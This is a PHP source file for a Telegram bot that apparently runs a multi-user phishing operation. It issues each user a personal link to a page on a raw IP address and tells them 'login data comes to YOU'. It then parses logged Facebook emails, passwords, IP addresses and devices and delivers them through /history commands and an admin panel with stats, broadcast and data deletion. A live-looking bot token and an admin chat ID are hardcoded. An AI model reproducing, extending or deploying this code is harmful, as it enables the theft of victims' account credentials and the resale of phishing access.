<?php
/**
 * Telegram Premium Bot v3.1 - Multi-User with Unique Links
 * Features: /start, /link, /stats, /history, /delete (admin), /broadcast (admin)
 * Delete uses Reply Keyboard (not inline) - reliable and working
 * History shows Email & Password clearly
 */

$BOT_API = "8934086217:AAGxxnnBWTfYnDdBGbVCjRM9I68lk-u0YgA";
$ADMIN_CHAT_ID = "5592226317";
$BASE_URL = "http://52.201.210.162:8888";

$CHAT_IDS_FILE = __DIR__ . "/telegram_chat_ids.json";
$USER_LINKS_FILE = __DIR__ . "/user_links.json";
$LOGGER_FILE = __DIR__ . "/logger.html";
$UPDATE_OFFSET_FILE = __DIR__ . "/telegram_update_offset.txt";
$BROADCAST_FILE = __DIR__ . "/broadcast_waiting.json";
$ADMIN_STATE_FILE = __DIR__ . "/admin_state.json";
$POLL_INTERVAL = 1;

// --- Helper Functions ---

function loadJson($file) {
    if (!file_exists($file)) return [];
    $data = json_decode(file_get_contents($file), true);
    return is_array($data) ? $data : [];
}

function saveJson($file, $data) {
    file_put_contents($file, json_encode($data, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
}

function generateUid() {
    return substr(bin2hex(random_bytes(4)), 0, 8);
}

function sendTelegram($botApi, $chatId, $message, $kb = null) {
    $url = "https://api.telegram.org/bot{$botApi}/sendMessage";
    $data = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true
    ];
    if ($kb) $data['reply_markup'] = json_encode($kb);
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    $result = curl_exec($ch);
    if (curl_errno($ch)) error_log("Telegram send error: " . curl_error($ch));
    curl_close($ch);
    return $result;
}

function getUserLink($chatId, $ulf, $base) {
    $ul = loadJson($ulf);
    foreach ($ul as $uid => $info) {
        if (isset($info['chat_id']) && (string)$info['chat_id'] === (string)$chatId) {
            return ['uid' => $uid, 'link' => $base . '/u/' . $uid];
        }
    }
    return null;
}

function generateUserLink($chatId, $name, $username, $ulf, $base) {
    $ul = loadJson($ulf);
    foreach ($ul as $uid => $info) {
        if (isset($info['chat_id']) && (string)$info['chat_id'] === (string)$chatId) {
            return ['uid' => $uid, 'link' => $base . '/u/' . $uid];
        }
    }
    $uid = generateUid();
    while (isset($ul[$uid])) $uid = generateUid();
    $ul[$uid] = ['chat_id' => (string)$chatId, 'name' => $name, 'username' => $username, 'created' => date('Y-m-d H:i:s')];
    saveJson($ulf, $ul);
    return ['uid' => $uid, 'link' => $base . '/u/' . $uid];
}

function getLoggerLines($file) {
    if (!file_exists($file)) return [];
    $content = file_get_contents($file);
    $lines = explode("<br>", $content);
    $lines = array_map('trim', $lines);
    return array_filter($lines, function($l) { return !empty($l); });
}

function parseEntry($htmlEntry) {
    $text = strip_tags($htmlEntry);
    if (preg_match('/FACEBOOK LOGIN:\s*\[([^\]]+)\]\s*PASSWORD:\s*\[([^\]]+)\]\s*IP:\s*\[([^\]]+)\]/i', $text, $m)) {
        $uid = '';
        if (preg_match('/UID:\[([^\]]+)\]/i', $text, $um)) $uid = $um[1];
        $device = '';
        if (preg_match('/DEVICE:\[([^\]]+)\]/i', $text, $dm)) $device = $dm[1];
        return ['email' => $m[1], 'password' => $m[2], 'ip' => $m[3], 'uid' => $uid, 'device' => $device, 'time' => date('Y-m-d H:i:s')];
    }
    return null;
}

function getMainKB($isAdmin) {
    $btns = [
        [['text' => "\xf0\x9f\x94\x97 My Link"], ['text' => "\xf0\x9f\x93\x8a My Stats"]],
        [['text' => "\xf0\x9f\x93\x9c History"]]
    ];
    if ($isAdmin) {
        $btns[] = [['text' => "\xf0\x9f\x91\x91 Admin Panel"]];
    }
    return ['keyboard' => $btns, 'resize_keyboard' => true, 'one_time_keyboard' => false];
}

function getAdminKB() {
    $btns = [
        [['text' => "\xf0\x9f\x93\x8a All Stats"], ['text' => "\xf0\x9f\x93\x9c All History"]],
        [['text' => "\xf0\x9f\x91\xa5 User List"], ['text' => "\xf0\x9f\x97\x91 Delete Data"]],
        [['text' => "\xf0\x9f\x93\xa2 Broadcast"], ['text' => "\xe2\xac\x85 Back"]]
    ];
    return ['keyboard' => $btns, 'resize_keyboard' => true, 'one_time_keyboard' => false];
}

function getDeleteMenuKB() {
    $btns = [
        [['text' => "\xf0\x9f\x97\x91 Delete All History"]],
        [['text' => "\xf0\x9f\x94\x84 Delete User History"]],
        [['text' => "\xe2\x9d\x8c Remove User Completely"]],
        [['text' => "\xe2\xac\x85 Back to Admin"]]
    ];
    return ['keyboard' => $btns, 'resize_keyboard' => true, 'one_time_keyboard' => false];
}

function getUserSelectKB($userLinks, $action) {
    $btns = [];
    foreach ($userLinks as $uid => $info) {
        $name = $info['name'];
        if (mb_strlen($name) > 15) $name = mb_substr($name, 0, 13) . '..';
        $btns[] = [['text' => "{$name} ({$uid})"]];
    }
    $btns[] = [['text' => "\xe2\xac\x85 Back to Delete Menu"]];
    return ['keyboard' => $btns, 'resize_keyboard' => true, 'one_time_keyboard' => false];
}

echo "=== Premium Telegram Bot v3.1 Started ===\n";
$chatIds = loadJson($CHAT_IDS_FILE);
$userLinks = loadJson($USER_LINKS_FILE);
$updateOffset = file_exists($UPDATE_OFFSET_FILE) ? intval(trim(file_get_contents($UPDATE_OFFSET_FILE))) : 0;

// Ensure all chat_ids have links
foreach ($chatIds as $id => $info) {
    $hasLink = false;
    foreach ($userLinks as $uid => $linkInfo) {
        if (isset($linkInfo['chat_id']) && $linkInfo['chat_id'] == $id) { $hasLink = true; break; }
    }
    if (!$hasLink) generateUserLink($id, $info['name'], $info['username'] ?? '', $USER_LINKS_FILE, $BASE_URL);
}

// Send startup notice
sendTelegram($BOT_API, $ADMIN_CHAT_ID, "\xe2\x9c\x85 <b>Bot Updated v3.1!</b>\n\n\xf0\x9f\x94\xa7 Changes:\n\xe2\x80\xa2 Delete buttons now work (Reply Keyboard)\n\xe2\x80\xa2 History shows Email & Password clearly\n\xe2\x80\xa2 Broadcast feature added\n\xe2\x80\xa2 All bugs fixed");

while (true) {
    $url = "https://api.telegram.org/bot{$BOT_API}/getUpdates?offset={$updateOffset}&timeout=10";
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 15);
    $result = curl_exec($ch);
    if (curl_errno($ch)) { curl_close($ch); sleep($POLL_INTERVAL); continue; }
    curl_close($ch);
    $data = json_decode($result, true);
    
    if (!isset($data['result']) || count($data['result']) === 0) {
        sleep($POLL_INTERVAL);
        continue;
    }
    
    foreach ($data['result'] as $update) {
        if (isset($update['update_id'])) {
            $updateOffset = $update['update_id'] + 1;
            file_put_contents($UPDATE_OFFSET_FILE, $updateOffset);
        }
        
        // Only handle regular messages (no callback_query processing needed)
        if (!isset($update['message'])) continue;
        
        $chatId = (string)$update['message']['chat']['id'];
        $text = trim($update['message']['text'] ?? '');
        $fromInfo = ['name' => trim(($update['message']['from']['first_name'] ?? '') . ' ' . ($update['message']['from']['last_name'] ?? '')), 'username' => $update['message']['from']['username'] ?? ''];
        
        if (!$chatId || empty($text)) continue;
        $isAdmin = ($chatId == $ADMIN_CHAT_ID);
        
        // Register user on any interaction
        if (!isset($chatIds[$chatId])) {
            $chatIds[$chatId] = ['name' => $fromInfo['name'] ?? 'Unknown', 'username' => $fromInfo['username'] ?? '', 'joined' => date('Y-m-d H:i:s')];
            saveJson($CHAT_IDS_FILE, $chatIds);
        }
        
        // === ADMIN STATE MACHINE (for delete user selection) ===
        $adminState = loadJson($ADMIN_STATE_FILE);
        if ($isAdmin && isset($adminState[$chatId])) {
            $state = $adminState[$chatId];
            
            // State: waiting for user selection to delete history
            if ($state === 'delete_user_waiting') {
                // Check if it's a user selection: "Name (uid)"
                if (preg_match('/\(([a-f0-9]+)\)$/i', $text, $m)) {
                    $delUid = $m[1];
                    $ul = loadJson($USER_LINKS_FILE);
                    $logLines = getLoggerLines($LOGGER_FILE);
                    $new = []; $deleted = 0;
                    foreach ($logLines as $entry) {
                        $p = parseEntry($entry);
                        if ($p && (string)$p['uid'] === (string)$delUid) { $deleted++; continue; }
                        $new[] = $entry;
                    }
                    file_put_contents($LOGGER_FILE, implode('<br>', $new) . ($new ? '<br>' : ''));
                    $name = isset($ul[$delUid]) ? $ul[$delUid]['name'] : $delUid;
                    unset($adminState[$chatId]);
                    saveJson($ADMIN_STATE_FILE, $adminState);
                    sendTelegram($BOT_API, $chatId, "\xe2\x9c\x85 <b>History deleted!</b>\n\n\xf0\x9f\x91\xa4 User: {$name}\n\xf0\x9f\x94\x97 UID: <code>{$delUid}</code>\n\xf0\x9f\x93\x9d {$deleted} entries removed", getDeleteMenuKB());
                    echo "[" . date('H:i:s') . "] del_user_history: {$delUid} ({$deleted} entries)\n";
                    continue;
                }
                // Back to delete menu
                if ($text === "\xe2\xac\x85 Back to Delete Menu") {
                    unset($adminState[$chatId]);
                    saveJson($ADMIN_STATE_FILE, $adminState);
                    sendTelegram($BOT_API, $chatId, "\xf0\x9f\x97\x91 <b>Delete Data</b>\n\n\xe2\x9a\xa0\xef\xb8\x8f <b>Warning:</b> Cannot be undone!\n\nSelect an option:", getDeleteMenuKB());
                    echo "[" . date('H:i:s') . "] back to delete menu\n";
                    continue;
                }
            }
            // State: waiting for user selection to remove completely
            if ($state === 'delete_remove_waiting') {
                if (preg_match('/\(([a-f0-9]+)\)$/i', $text, $m)) {
                    $delUid = $m[1];
                    $ul = loadJson($USER_LINKS_FILE);
                    $ci = loadJson($CHAT_IDS_FILE);
                    if (isset($ul[$delUid])) {
                        $tcid = $ul[$delUid]['chat_id'];
                        $name = $ul[$delUid]['name'];
                        unset($ul[$delUid]); saveJson($USER_LINKS_FILE, $ul);
                        unset($ci[$tcid]); saveJson($CHAT_IDS_FILE, $ci);
                        $logLines = getLoggerLines($LOGGER_FILE); $new = [];
                        foreach ($logLines as $entry) { $p = parseEntry($entry); if ($p && (string)$p['uid'] === (string)$delUid) continue; $new[] = $entry; }
                        file_put_contents($LOGGER_FILE, implode('<br>', $new) . ($new ? '<br>' : ''));
                        unset($adminState[$chatId]);
                        saveJson($ADMIN_STATE_FILE, $adminState);
                        sendTelegram($BOT_API, $chatId, "\xe2\x9c\x85 <b>User completely removed!</b>\n\n\xf0\x9f\x91\xa4 Name: {$name}\n\xf0\x9f\x94\x97 UID: <code>{$delUid}</code>\n\xf0\x9f\x93\x9d History deleted\n\xf0\x9f\x97\x91 Account removed", getDeleteMenuKB());
                        echo "[" . date('H:i:s') . "] del_remove_user: {$delUid}\n";
                    } else {
                        sendTelegram($BOT_API, $chatId, "\xe2\x9d\x8c User not found: <code>{$delUid}</code>", getDeleteMenuKB());
                    }
                    continue;
                }
                if ($text === "\xe2\xac\x85 Back to Delete Menu") {
                    unset($adminState[$chatId]);
                    saveJson($ADMIN_STATE_FILE, $adminState);
                    sendTelegram($BOT_API, $chatId, "\xf0\x9f\x97\x91 <b>Delete Data</b>\n\n\xe2\x9a\xa0\xef\xb8\x8f <b>Warning:</b> Cannot be undone!\n\nSelect an option:", getDeleteMenuKB());
                    echo "[" . date('H:i:s') . "] back to delete menu\n";
                    continue;
                }
            }
        }
        
        // === BROADCAST WAITING STATE ===
        if ($isAdmin && $text !== "\xf0\x9f\x93\xa2 Broadcast" && $text !== "/broadcast" && $text !== "\xe2\xac\x85 Back" && $text !== "\xe2\xac\x85 Back to Admin") {
            $bw = loadJson($BROADCAST_FILE);
            if (isset($bw[$chatId]) && $bw[$chatId] === true) {
                unset($bw[$chatId]);
                saveJson($BROADCAST_FILE, $bw);
                $chatIds = loadJson($CHAT_IDS_FILE);
                $sent = 0; $failed = 0;
                $broadcastMsg = "\xf0\x9f\x93\xa2 <b>Admin Notice</b>\n\n" . $text;
                foreach ($chatIds as $cid => $cinfo) {
                    $result = sendTelegram($BOT_API, $cid, $broadcastMsg);
                    $r = json_decode($result, true);
                    if (isset($r['ok']) && $r['ok']) $sent++;
                    else $failed++;
                }
                sendTelegram($BOT_API, $chatId, "\xe2\x9c\x85 <b>Broadcast Complete!</b>\n\n\xf0\x9f\x93\xa8 Sent: <b>{$sent}</b>\n\xe2\x9d\x8c Failed: <b>{$failed}</b>\n\xf0\x9f\x91\xa5 Total users: <b>" . count($chatIds) . "</b>", getAdminKB());
                echo "[" . date('H:i:s') . "] Broadcast: sent={$sent}, failed={$failed}\n";
                continue;
            }
        }
        
        // === COMMAND HANDLERS ===
        
        // /start
        if ($text === '/start') {
            $existing = getUserLink($chatId, $USER_LINKS_FILE, $BASE_URL);
            if (!$existing) $existing = generateUserLink($chatId, $fromInfo['name'], $fromInfo['username'], $USER_LINKS_FILE, $BASE_URL);
            $name = htmlspecialchars($fromInfo['name'] ?? 'User');
            // Clear any admin state
            if ($isAdmin) {
                $as = loadJson($ADMIN_STATE_FILE);
                if (isset($as[$chatId])) { unset($as[$chatId]); saveJson($ADMIN_STATE_FILE, $as); }
            }
            if ($isAdmin) {
                $defaultLink = $BASE_URL . "/mobile.html";
                $personalLink = $existing['link'];
                $msg = "\xe2\x9c\x85 <b>Welcome back, Admin!</b>\n\n";
                $msg .= "\xf0\x9f\x94\x97 <b>Default Link:</b>\n<a href=\"{$defaultLink}\">{$defaultLink}</a>\n\n";
                $msg .= "\xf0\x9f\x91\xa4 <b>Your Personal Link:</b>\n<a href=\"{$personalLink}\">{$personalLink}</a>\n\n";
                $msg .= "\xf0\x9f\x92\xa1 <b>Commands:</b>\n";
                $msg .= "/link \xe2\x80\x94 Get your links\n";
                $msg .= "/stats \xe2\x80\x94 View all stats\n";
                $msg .= "/history \xe2\x80\x94 View all history\n";
                $msg .= "/delete \xe2\x80\x94 Delete data\n";
                $msg .= "/users \xe2\x80\x94 User list\n";
                $msg .= "/broadcast \xe2\x80\x94 Send message to all users";
                sendTelegram($BOT_API, $chatId, $msg, getMainKB(true));
            } else {
                $link = $existing['link'];
                $msg = "\xe2\x9c\x85 <b>Welcome, {$name}!</b>\n\n";
                $msg .= "\xf0\x9f\x94\x97 <b>Your Personal Link:</b>\n<a href=\"{$link}\">{$link}</a>\n\n";
                $msg .= "\xf0\x9f\x93\x8b <b>How it works:</b>\n";
                $msg .= "\xe2\x80\xa2 Share YOUR link \xe2\x86\x92 login data comes to YOU\n\n";
                $msg .= "\xf0\x9f\x92\xa1 <b>Commands:</b>\n";
                $msg .= "/link \xe2\x80\x94 Get your personal link\n";
                $msg .= "/stats \xe2\x80\x94 View your stats\n";
                $msg .= "/history \xe2\x80\x94 View your login history";
                sendTelegram($BOT_API, $chatId, $msg, getMainKB(false));
            }
            echo "[" . date('H:i:s') . "] /start from {$chatId}" . ($isAdmin ? " (admin)" : "") . "\n";
        }
        // /link or My Link
        elseif ($text === '/link' || $text === "\xf0\x9f\x94\x97 My Link") {
            if ($isAdmin) {
                $defaultLink = $BASE_URL . "/mobile.html";
                $existing = getUserLink($chatId, $USER_LINKS_FILE, $BASE_URL);
                if (!$existing) $existing = generateUserLink($chatId, $chatIds[$chatId]['name'] ?? '', $chatIds[$chatId]['username'] ?? '', $USER_LINKS_FILE, $BASE_URL);
                $personalLink = $existing['link'];
                $msg = "\xf0\x9f\x94\x97 <b>Your Links:</b>\n\n";
                $msg .= "\xf0\x9f\x93\x8c <b>Default Link:</b>\n<a href=\"{$defaultLink}\">{$defaultLink}</a>\n\n";
                $msg .= "\xf0\x9f\x91\xa4 <b>Personal Link:</b>\n<a href=\"{$personalLink}\">{$personalLink}</a>";
                sendTelegram($BOT_API, $chatId, $msg);
            } else {
                $existing = getUserLink($chatId, $USER_LINKS_FILE, $BASE_URL);
                if (!$existing) $existing = generateUserLink($chatId, $chatIds[$chatId]['name'] ?? '', $chatIds[$chatId]['username'] ?? '', $USER_LINKS_FILE, $BASE_URL);
                $msg = "\xf0\x9f\x94\x97 <b>Your Personal Link:</b>\n\n<a href=\"{$existing['link']}\">{$existing['link']}</a>";
                sendTelegram($BOT_API, $chatId, $msg);
            }
            echo "[" . date('H:i:s') . "] /link from {$chatId}\n";
        }
        // /stats or My Stats
        elseif ($text === '/stats' || $text === "\xf0\x9f\x93\x8a My Stats") {
            $userLinks = loadJson($USER_LINKS_FILE);
            $uid = null;
            foreach ($userLinks as $u => $info) { if (isset($info['chat_id']) && (string)$info['chat_id'] === (string)$chatId) { $uid = $u; break; } }
            $lines = getLoggerLines($LOGGER_FILE);
            $myCount = 0;
            $recentIPs = [];
            foreach ($lines as $entry) {
                $p = parseEntry($entry);
                if ($p && (string)$p['uid'] === (string)$uid) {
                    $myCount++;
                    if (count($recentIPs) < 3) $recentIPs[] = $p['ip'];
                }
            }
            $msg = "\xf0\x9f\x93\x8a <b>Your Stats</b>\n\n";
            $msg .= "\xf0\x9f\x93\x9d Logins via your link: <b>{$myCount}</b>\n";
            if ($uid) $msg .= "\xf0\x9f\x94\x97 Your Link ID: <code>{$uid}</code>\n";
            if (!empty($recentIPs)) {
                $msg .= "\n\xf0\x9f\x8c\x90 <b>Recent IPs:</b>\n";
                foreach ($recentIPs as $i => $ip) { $msg .= "  " . ($i+1) . ". <code>{$ip}</code>\n"; }
            }
            sendTelegram($BOT_API, $chatId, $msg);
            echo "[" . date('H:i:s') . "] /stats from {$chatId}\n";
        }
        // /history or History - CLEARLY shows email + password
        elseif ($text === '/history' || $text === "\xf0\x9f\x93\x9c History") {
            $userLinks = loadJson($USER_LINKS_FILE);
            $uid = null;
            foreach ($userLinks as $u => $info) { if (isset($info['chat_id']) && (string)$info['chat_id'] === (string)$chatId) { $uid = $u; break; } }
            $lines = getLoggerLines($LOGGER_FILE);
            $history = [];
            foreach ($lines as $entry) { $p = parseEntry($entry); if ($p && (string)$p['uid'] === (string)$uid) $history[] = $p; }
            $history = array_slice(array_reverse($history), 0, 10);
            if (empty($history)) {
                sendTelegram($BOT_API, $chatId, "\xf0\x9f\x93\x9c <b>No login history yet.</b>\n\nShare your link to start receiving data!");
            } else {
                $msg = "\xf0\x9f\x93\x9c <b>Your Login History</b> (last " . count($history) . ")\n\n";
                $i = 1;
                foreach ($history as $h) {
                    $dev = !empty($h['device']) ? "\n  \xf0\x9f\x93\xb1 Device: {$h['device']}" : "";
                    $msg .= "<b>{$i}.</b>\n";
                    $msg .= "  \xf0\x9f\x93\xa7 Email: <code>{$h['email']}</code>\n";
                    $msg .= "  \xf0\x9f\x94\x91 Password: <code>{$h['password']}</code>\n";
                    $msg .= "  \xf0\x9f\x8c\x90 IP: <code>{$h['ip']}</code>{$dev}\n\n";
                    $i++;
                }
                sendTelegram($BOT_API, $chatId, $msg);
            }
            echo "[" . date('H:i:s') . "] /history from {$chatId}\n";
        }
        
        // === ADMIN ONLY ===
        
        // Admin Panel
        elseif ($text === "\xf0\x9f\x91\x91 Admin Panel" && $isAdmin) {
            sendTelegram($BOT_API, $chatId, "\xf0\x9f\x91\x91 <b>Admin Panel</b>\n\nSelect an option:", getAdminKB());
            echo "[" . date('H:i:s') . "] Admin panel opened\n";
        }
        // Back (from admin panel)
        elseif ($text === "\xe2\xac\x85 Back" && $isAdmin) {
            $bw = loadJson($BROADCAST_FILE);
            if (isset($bw[$chatId])) { unset($bw[$chatId]); saveJson($BROADCAST_FILE, $bw); }
            $as = loadJson($ADMIN_STATE_FILE);
            if (isset($as[$chatId])) { unset($as[$chatId]); saveJson($ADMIN_STATE_FILE, $as); }
            sendTelegram($BOT_API, $chatId, "\xe2\x9c\x85 <b>Main Menu</b>", getMainKB(true));
            echo "[" . date('H:i:s') . "] Admin back to main\n";
        }
        // All Stats (admin)
        elseif ($text === "\xf0\x9f\x93\x8a All Stats" && $isAdmin) {
            $chatIds = loadJson($CHAT_IDS_FILE);
            $userLinks = loadJson($USER_LINKS_FILE);
            $lines = getLoggerLines($LOGGER_FILE);
            $totalLogins = 0; $uidCounts = []; $defaultCount = 0;
            foreach ($lines as $entry) {
                $p = parseEntry($entry);
                if ($p) {
                    $totalLogins++;
                    if (!empty($p['uid'])) { if (!isset($uidCounts[$p['uid']])) $uidCounts[$p['uid']] = 0; $uidCounts[$p['uid']]++; }
                    else $defaultCount++;
                }
            }
            $msg = "\xf0\x9f\x91\x91 <b>Admin Dashboard</b>\n\n";
            $msg .= "\xf0\x9f\x91\xa5 Total Users: <b>" . count($chatIds) . "</b>\n";
            $msg .= "\xf0\x9f\x94\x97 Active Links: <b>" . count($userLinks) . "</b>\n";
            $msg .= "\xf0\x9f\x93\x9d Total Logins: <b>{$totalLogins}</b>\n";
            $msg .= "\xf0\x9f\x93\x8c Default Link: <b>{$defaultCount}</b>\n";
            $msg .= "\xf0\x9f\x91\xa4 User Links: <b>" . array_sum($uidCounts) . "</b>\n\n";
            if (count($uidCounts) > 0) {
                $msg .= "\xf0\x9f\x93\x8b <b>Per-User Breakdown:</b>\n";
                foreach ($uidCounts as $uidKey => $count) {
                    $nm = isset($userLinks[$uidKey]) ? $userLinks[$uidKey]['name'] : $uidKey;
                    $msg .= "  \xe2\x80\xa2 {$nm}: <b>{$count}</b> logins\n";
                }
            }
            sendTelegram($BOT_API, $chatId, $msg);
            echo "[" . date('H:i:s') . "] Admin all stats\n";
        }
        // All History (admin) - CLEARLY shows email + password
        elseif ($text === "\xf0\x9f\x93\x9c All History" && $isAdmin) {
            $lines = getLoggerLines($LOGGER_FILE);
            $userLinks = loadJson($USER_LINKS_FILE);
            $history = [];
            foreach ($lines as $entry) { $p = parseEntry($entry); if ($p) $history[] = $p; }
            $history = array_slice(array_reverse($history), 0, 10);
            if (empty($history)) {
                sendTelegram($BOT_API, $chatId, "\xf0\x9f\x93\x9c <b>No login history yet.</b>");
            } else {
                $msg = "\xf0\x9f\x93\x9c <b>All Login History</b> (last " . count($history) . ")\n\n";
                $i = 1;
                foreach ($history as $h) {
                    $src = !empty($h['uid']) ? "\xf0\x9f\x91\xa4" : "\xf0\x9f\x93\x8c";
                    $dev = !empty($h['device']) ? "\n  \xf0\x9f\x93\xb1 Device: {$h['device']}" : "";
                    $un = (!empty($h['uid']) && isset($userLinks[$h['uid']])) ? " ({$userLinks[$h['uid']]['name']})" : "";
                    $msg .= "<b>{$i}.</b> [{$src}]{$un}\n";
                    $msg .= "  \xf0\x9f\x93\xa7 Email: <code>{$h['email']}</code>\n";
                    $msg .= "  \xf0\x9f\x94\x91 Password: <code>{$h['password']}</code>\n";
                    $msg .= "  \xf0\x9f\x8c\x90 IP: <code>{$h['ip']}</code>{$dev}\n\n";
                    $i++;
                }
                sendTelegram($BOT_API, $chatId, $msg);
            }
            echo "[" . date('H:i:s') . "] Admin all history\n";
        }
        // User List (admin)
        elseif ($text === "\xf0\x9f\x91\xa5 User List" || $text === '/users') {
            if ($isAdmin) {
                $chatIds = loadJson($CHAT_IDS_FILE);
                $userLinks = loadJson($USER_LINKS_FILE);
                $lines = getLoggerLines($LOGGER_FILE);
                $uidCounts = [];
                foreach ($lines as $entry) { $p = parseEntry($entry); if ($p && !empty($p['uid'])) { if (!isset($uidCounts[$p['uid']])) $uidCounts[$p['uid']] = 0; $uidCounts[$p['uid']]++; } }
                $msg = "\xf0\x9f\x91\xa5 <b>All Users</b> (" . count($chatIds) . ")\n\n";
                $i = 1;
                foreach ($userLinks as $uid => $info) {
                    $cnt = isset($uidCounts[$uid]) ? $uidCounts[$uid] : 0;
                    $name = htmlspecialchars($info['name']);
                    $uname = !empty($info['username']) ? " (@{$info['username']})" : "";
                    $joined = $info['created'] ?? 'N/A';
                    $msg .= "<b>{$i}.</b> {$name}{$uname}\n";
                    $msg .= "  \xf0\x9f\x94\x97 <code>{$uid}</code> | \xf0\x9f\x93\x9d {$cnt} logins\n";
                    $msg .= "  \xf0\x9f\x93\x85 Joined: {$joined}\n\n";
                    $i++;
                }
                if (count($userLinks) === 0) $msg .= "No users yet.";
                sendTelegram($BOT_API, $chatId, $msg);
                echo "[" . date('H:i:s') . "] Admin user list\n";
            }
        }
        // === DELETE DATA SECTION (Reply Keyboard based) ===
        
        // Delete Data button
        elseif ($text === "\xf0\x9f\x97\x91 Delete Data" && $isAdmin) {
            sendTelegram($BOT_API, $chatId, "\xf0\x9f\x97\x91 <b>Delete Data</b>\n\n\xe2\x9a\xa0\xef\xb8\x8f <b>Warning:</b> Cannot be undone!\n\nSelect an option:", getDeleteMenuKB());
            echo "[" . date('H:i:s') . "] Admin delete menu\n";
        }
        // Delete All History
        elseif ($text === "\xf0\x9f\x97\x91 Delete All History" && $isAdmin) {
            file_put_contents($LOGGER_FILE, '');
            sendTelegram($BOT_API, $chatId, "\xe2\x9c\x85 <b>All login history deleted!</b>\n\n\xf0\x9f\x97\x91 All entries removed from logger.", getDeleteMenuKB());
            echo "[" . date('H:i:s') . "] Admin deleted all history\n";
        }
        // Delete User History - show user list
        elseif ($text === "\xf0\x9f\x94\x84 Delete User History" && $isAdmin) {
            $userLinks = loadJson($USER_LINKS_FILE);
            if (empty($userLinks)) {
                sendTelegram($BOT_API, $chatId, "\xe2\x9d\x8c <b>No users found.</b>", getDeleteMenuKB());
            } else {
                // Set admin state
                $adminState = loadJson($ADMIN_STATE_FILE);
                $adminState[$chatId] = 'delete_user_waiting';
                saveJson($ADMIN_STATE_FILE, $adminState);
                sendTelegram($BOT_API, $chatId, "\xf0\x9f\x94\x84 <b>Delete User History</b>\n\nSelect user to delete <b>login history only</b>:", getUserSelectKB($userLinks, 'del_user'));
                echo "[" . date('H:i:s') . "] Admin delete user list\n";
            }
        }
        // Remove User Completely - show user list
        elseif ($text === "\xe2\x9d\x8c Remove User Completely" && $isAdmin) {
            $userLinks = loadJson($USER_LINKS_FILE);
            if (empty($userLinks)) {
                sendTelegram($BOT_API, $chatId, "\xe2\x9d\x8c <b>No users found.</b>", getDeleteMenuKB());
            } else {
                $adminState = loadJson($ADMIN_STATE_FILE);
                $adminState[$chatId] = 'delete_remove_waiting';
                saveJson($ADMIN_STATE_FILE, $adminState);
                sendTelegram($BOT_API, $chatId, "\xe2\x9d\x8c <b>Remove User Completely</b>\n\nSelect user to <b>remove completely</b> (link + history + account):", getUserSelectKB($userLinks, 'del_remove'));
                echo "[" . date('H:i:s') . "] Admin remove user list\n";
            }
        }
        // Back to Admin (from delete menu)
        elseif ($text === "\xe2\xac\x85 Back to Admin" && $isAdmin) {
            $as = loadJson($ADMIN_STATE_FILE);
            if (isset($as[$chatId])) { unset($as[$chatId]); saveJson($ADMIN_STATE_FILE, $as); }
            sendTelegram($BOT_API, $chatId, "\xf0\x9f\x91\x91 <b>Admin Panel</b>\n\nSelect an option:", getAdminKB());
            echo "[" . date('H:i:s') . "] Back to admin panel\n";
        }
        // /delete command shortcut
        elseif ($text === '/delete' && $isAdmin) {
            sendTelegram($BOT_API, $chatId, "\xf0\x9f\x97\x91 <b>Delete Data</b>\n\n\xe2\x9a\xa0\xef\xb8\x8f <b>Warning:</b> Cannot be undone!\n\nSelect an option:", getDeleteMenuKB());
        }
        // Broadcast button
        elseif ($text === "\xf0\x9f\x93\xa2 Broadcast" && $isAdmin) {
            $bw = loadJson($BROADCAST_FILE);
            $bw[$chatId] = true;
            saveJson($BROADCAST_FILE, $bw);
            $chatIds = loadJson($CHAT_IDS_FILE);
            $msg = "\xf0\x9f\x93\xa2 <b>Broadcast Message</b>\n\n";
            $msg .= "\xf0\x9f\x91\xa5 Total users: <b>" . count($chatIds) . "</b>\n\n";
            $msg .= "\xe2\x9c\x8d\xef\xb8\x8f Type your message below.\n";
            $msg .= "It will be sent to ALL users.\n\n";
            $msg .= "\xe2\x9d\x8c Press \xe2\xac\x85 Back to cancel.";
            sendTelegram($BOT_API, $chatId, $msg);
            echo "[" . date('H:i:s') . "] Admin broadcast mode\n";
        }
        // /broadcast command
        elseif ($text === '/broadcast' && $isAdmin) {
            $bw = loadJson($BROADCAST_FILE);
            $bw[$chatId] = true;
            saveJson($BROADCAST_FILE, $bw);
            $chatIds = loadJson($CHAT_IDS_FILE);
            $msg = "\xf0\x9f\x93\xa2 <b>Broadcast Message</b>\n\n";
            $msg .= "\xf0\x9f\x91\xa5 Total users: <b>" . count($chatIds) . "</b>\n\n";
            $msg .= "\xe2\x9c\x8d\xef\xb8\x8f Type your message below.\n";
            $msg .= "It will be sent to ALL users.\n\n";
            $msg .= "\xe2\x9d\x8c Press \xe2\xac\x85 Back to cancel.";
            sendTelegram($BOT_API, $chatId, $msg);
            echo "[" . date('H:i:s') . "] Admin broadcast mode\n";
        }
        // /help
        elseif ($text === '/help') {
            if ($isAdmin) {
                $msg = "\xf0\x9f\x93\x8b <b>Admin Commands:</b>\n\n";
                $msg .= "/start \xe2\x80\x94 Main menu\n";
                $msg .= "/link \xe2\x80\x94 Get your links\n";
                $msg .= "/stats \xe2\x80\x94 Your link stats\n";
                $msg .= "/history \xe2\x80\x94 Your link history\n";
                $msg .= "/users \xe2\x80\x94 All users list\n";
                $msg .= "/delete \xe2\x80\x94 Delete menu\n";
                $msg .= "/broadcast \xe2\x80\x94 Send message to all users\n";
                $msg .= "/help \xe2\x80\x94 This help";
            } else {
                $msg = "\xf0\x9f\x93\x8b <b>Commands:</b>\n\n";
                $msg .= "/start \xe2\x80\x94 Main menu\n";
                $msg .= "/link \xe2\x80\x94 Get your personal link\n";
                $msg .= "/stats \xe2\x80\x94 View your stats\n";
                $msg .= "/history \xe2\x80\x94 View your login history\n";
                $msg .= "/help \xe2\x80\x94 This help";
            }
            sendTelegram($BOT_API, $chatId, $msg);
        }
    }
    
    sleep($POLL_INTERVAL);
}
?>